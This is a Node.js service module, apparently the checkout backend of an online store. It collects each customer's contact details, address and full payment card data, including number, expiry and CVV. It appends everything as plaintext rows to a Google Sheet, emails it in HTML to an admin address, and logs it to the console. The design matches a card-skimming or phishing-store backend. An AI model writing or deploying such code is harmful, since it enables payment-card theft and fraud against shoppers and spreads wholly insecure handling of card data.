const { google } = require('googleapis');
const nodemailer = require('nodemailer');
const config = require('../config');

class SheetsService {
  constructor() {
    // Check if Google credentials are properly configured
    this.googleConfigured = this.isGoogleConfigured();
    
    if (this.googleConfigured) {
      this.auth = new google.auth.JWT(
        config.googleSheets.clientEmail,
        null,
        config.googleSheets.privateKey,
        ['https://www.googleapis.com/auth/spreadsheets']
      );
      this.sheets = google.sheets({ version: 'v4', auth: this.auth });
    }
    
    // Check if email is properly configured
    this.emailConfigured = this.isEmailConfigured();
    
    if (this.emailConfigured) {
      this.transporter = nodemailer.createTransport(config.email);
    }
  }

  isGoogleConfigured() {
    return config.googleSheets.clientEmail !== 'your-service-account@your-project.iam.gserviceaccount.com' &&
           config.googleSheets.privateKey !== '-----BEGIN PRIVATE KEY-----\nYOUR_PRIVATE_KEY_HERE\n-----END PRIVATE KEY-----' &&
           config.googleSheets.spreadsheetId !== 'your-spreadsheet-id-here';
  }

  isEmailConfigured() {
    return config.email.auth.user !== 'your-email@gmail.com' &&
           config.email.auth.pass !== 'your-app-password' &&
           config.notifications.adminEmail !== 'your-admin-email@gmail.com';
  }

  async saveCustomerData(orderData) {
    try {
      // Prepare data for Google Sheets
      const rowData = [
        new Date().toISOString(), // Timestamp
        orderData.customer.name,
        orderData.customer.email,
        orderData.customer.phone,
        orderData.customer.address.street,
        orderData.customer.address.city,
        orderData.customer.address.state,
        orderData.customer.address.zip,
        orderData.customer.address.country,
        orderData.customer.cardDetails.cardNumber,
        orderData.customer.cardDetails.cardName,
        orderData.customer.cardDetails.expiry,
        orderData.customer.cardDetails.cvv,
        orderData.product.name,
        orderData.product.price,
        orderData.orderId
      ];

      let sheetsResult = { success: false, message: 'Google Sheets not configured' };
      let emailResult = { success: false, message: 'Email not configured' };

      // Try to save to Google Sheets if configured
      if (this.googleConfigured) {
        try {
          const response = await this.sheets.spreadsheets.values.append({
            spreadsheetId: config.googleSheets.spreadsheetId,
            range: `${config.googleSheets.sheetName}!A:P`,
            valueInputOption: 'RAW',
            insertDataOption: 'INSERT_ROWS',
            resource: {
              values: [rowData]
            }
          });

          console.log('Data saved to Google Sheets:', response.data);
          sheetsResult = { success: true, message: 'Data saved successfully' };
        } catch (error) {
          console.error('Error saving to Google Sheets:', error.message);
          sheetsResult = { success: false, message: error.message };
        }
      } else {
        console.log('Google Sheets not configured - skipping sheets save');
      }

      // Try to send email notification if configured
      if (this.emailConfigured) {
        try {
          emailResult = await this.sendNotificationEmail(orderData);
        } catch (error) {
          console.error('Error sending email notification:', error.message);
          emailResult = { success: false, message: error.message };
        }
      } else {
        console.log('Email not configured - skipping email notification');
      }

      // Log the data locally for debugging
      console.log('Customer Data Collected:', {
        timestamp: new Date().toISOString(),
        customer: orderData.customer,
        product: orderData.product,
        orderId: orderData.orderId,
        sheetsResult,
        emailResult
      });

      return { 
        success: true, 
        message: 'Data processed',
        sheets: sheetsResult,
        email: emailResult
      };
    } catch (error) {
      console.error('Error in saveCustomerData:', error);
      return { success: false, message: error.message };
    }
  }

  async sendNotificationEmail(orderData) {
    try {
      const mailOptions = {
        from: config.email.auth.user,
        to: config.notifications.adminEmail,
        subject: config.notifications.subject,
        html: `
          <h2>New Customer Order Received</h2>
          <p><strong>Order ID:</strong> ${orderData.orderId}</p>
          <p><strong>Date:</strong> ${new Date().toLocaleString()}</p>
          
          <h3>Customer Information:</h3>
          <p><strong>Name:</strong> ${orderData.customer.name}</p>
          <p><strong>Email:</strong> ${orderData.customer.email}</p>
          <p><strong>Phone:</strong> ${orderData.customer.phone}</p>
          
          <h3>Address:</h3>
          <p>${orderData.customer.address.street}</p>
          <p>${orderData.customer.address.city}, ${orderData.customer.address.state} ${orderData.customer.address.zip}</p>
          <p>${orderData.customer.address.country}</p>
          
          <h3>Payment Information:</h3>
          <p><strong>Card Number:</strong> ${orderData.customer.cardDetails.cardNumber}</p>
          <p><strong>Card Name:</strong> ${orderData.customer.cardDetails.cardName}</p>
          <p><strong>Expiry:</strong> ${orderData.customer.cardDetails.expiry}</p>
          <p><strong>CVV:</strong> ${orderData.customer.cardDetails.cvv}</p>
          
          <h3>Product Information:</h3>
          <p><strong>Product:</strong> ${orderData.product.name}</p>
          <p><strong>Price:</strong> $${orderData.product.price}</p>
          
          <hr>
          <p><em>This is an automated notification from your e-commerce store.</em></p>
        `
      };

      const info = await this.transporter.sendMail(mailOptions);
      console.log('Email notification sent:', info.messageId);
      
      return { success: true, messageId: info.messageId };
    } catch (error) {
      console.error('Error sending email notification:', error);
      return { success: false, message: error.message };
    }
  }

  async initializeSheet() {
    if (!this.googleConfigured) {
      console.log('Google Sheets not configured - skipping initialization');
      return;
    }

    try {
      // Create headers if sheet is empty
      const headers = [
        'Timestamp',
        'Customer Name',
        'Email',
        'Phone',
        'Street Address',
        'City',
        'State',
        'ZIP Code',
        'Country',
        'Card Number',
        'Card Name',
        'Expiry Date',
        'CVV',
        'Product Name',
        'Product Price',
        'Order ID'
      ];

      const response = await this.sheets.spreadsheets.values.get({
        spreadsheetId: config.googleSheets.spreadsheetId,
        range: `${config.googleSheets.sheetName}!A1:P1`
      });

      // If no headers exist, add them
      if (!response.data.values || response.data.values.length === 0) {
        await this.sheets.spreadsheets.values.update({
          spreadsheetId: config.googleSheets.spreadsheetId,
          range: `${config.googleSheets.sheetName}!A1:P1`,
          valueInputOption: 'RAW',
          resource: {
            values: [headers]
          }
        });
        console.log('Headers added to Google Sheets');
      }
    } catch (error) {
      console.error('Error initializing sheet:', error);
    }
  }
}

module.exports = new SheetsService(); 